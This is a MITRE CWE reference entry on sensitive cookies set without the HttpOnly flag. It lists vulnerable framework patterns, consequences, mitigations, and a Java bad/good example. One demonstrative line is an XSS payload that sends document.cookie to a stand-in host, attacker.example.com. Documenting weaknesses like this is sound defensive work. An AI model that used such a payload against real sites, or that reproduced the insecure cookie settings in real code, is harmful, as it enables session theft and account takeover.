# CWE-1004: Sensitive Cookie Without 'HttpOnly' Flag
Source: MITRE CWE
URL: https://cwe.mitre.org/data/definitions/1004.html
Version: CWE 5.0 (2026-10-28)
License: CWE © The MITRE Corporation, used under the CWE Terms of Use (https://cwe.mitre.org/about/termsofuse.html)

Abstraction: Variant

## Description
[CWE-1004: Sensitive Cookie Without 'HttpOnly' Flag › Description]

The product uses a cookie to store sensitive information, but the cookie is not marked with the HttpOnly flag.

## Vulnerable Code Patterns
[CWE-1004: Sensitive Cookie Without 'HttpOnly' Flag › Vulnerable Code Patterns]

Typical vulnerable code for CWE-1004 (Sensitive Cookie Without HttpOnly Flag), curated by this project (not MITRE text):
- Express: res.cookie('session', token)  res.cookie without { httpOnly: true }  express-session cookie: { httpOnly: false }
- Flask: resp.set_cookie('session_id', sid)  set_cookie without httponly=True  SESSION_COOKIE_HTTPONLY = False
- Django: SESSION_COOKIE_HTTPONLY = False  CSRF/auth cookies readable by document.cookie
- Java: new Cookie("JSESSIONID", id)  response.addCookie(cookie) without cookie.setHttpOnly(true)  setHttpOnly
- PHP: setcookie("auth", $token)  setcookie without httponly  session.cookie_httponly = 0
- C#: new HttpCookie("auth") { HttpOnly = false }  JS: document.cookie = "token=" + jwt  storing tokens in localStorage

Fix for CWE-1004: Set the HttpOnly attribute (along with Secure and SameSite) on session and other sensitive cookies so client-side scripts cannot read them, preferably via the framework's session configuration.
See: Session Management Cheat Sheet, HTTP Headers Cheat Sheet.

## Common Consequences
[CWE-1004: Sensitive Cookie Without 'HttpOnly' Flag › Common Consequences]

- Scope: Confidentiality; Impact: Read Application Data. If the HttpOnly flag is not set, then sensitive information stored in the cookie may be exposed to unintended parties.
- Scope: Integrity; Impact: Gain Privileges or Assume Identity. If the cookie in question is an authentication cookie, then not setting the HttpOnly flag may allow an adversary to steal authentication data (e.g., a session ID) and assume the identity of the user.

## Potential Mitigations
[CWE-1004: Sensitive Cookie Without 'HttpOnly' Flag › Potential Mitigations]

**Phase: Implementation**

Leverage the HttpOnly flag when setting a sensitive cookie in a response.

Effectiveness: High

## Demonstrative Examples
[CWE-1004: Sensitive Cookie Without 'HttpOnly' Flag › Demonstrative Examples]

### Example 1
[CWE-1004: Sensitive Cookie Without 'HttpOnly' Flag › Demonstrative Examples › Example 1]

In this example, a cookie is used to store a session ID for a client's interaction with a website. The intention is that the cookie will be sent to the website with each request made by the client.

The snippet of code below establishes a new cookie to hold the sessionID.

*Example code (Bad, Java):*

```java
String sessionID = generateSessionId();
Cookie c = new Cookie("session_id", sessionID);
response.addCookie(c);
```

The HttpOnly flag is not set for the cookie. An attacker who can perform XSS could insert malicious script such as:

*Example code (Attack, JavaScript):*

```javascript
document.write('<img src="http://attacker.example.com/collect-cookies?cookie=' + document.cookie . '">'
```

When the client loads and executes this script, it makes a request to the attacker-controlled web site. The attacker can then log the request and steal the cookie.

[CWE-1004: Sensitive Cookie Without 'HttpOnly' Flag › Demonstrative Examples › Example 1]

To mitigate the risk, use the setHttpOnly(true) method.

*Example code (Good, Java):*

```java
String sessionID = generateSessionId();
Cookie c = new Cookie("session_id", sessionID);
c.setHttpOnly(true);
response.addCookie(c);
```

## Related Weaknesses
[CWE-1004: Sensitive Cookie Without 'HttpOnly' Flag › Related Weaknesses]

- ChildOf CWE-732: Incorrect Permission Assignment for Critical Resource

Related OWASP Cheat Sheets: Session Management Cheat Sheet
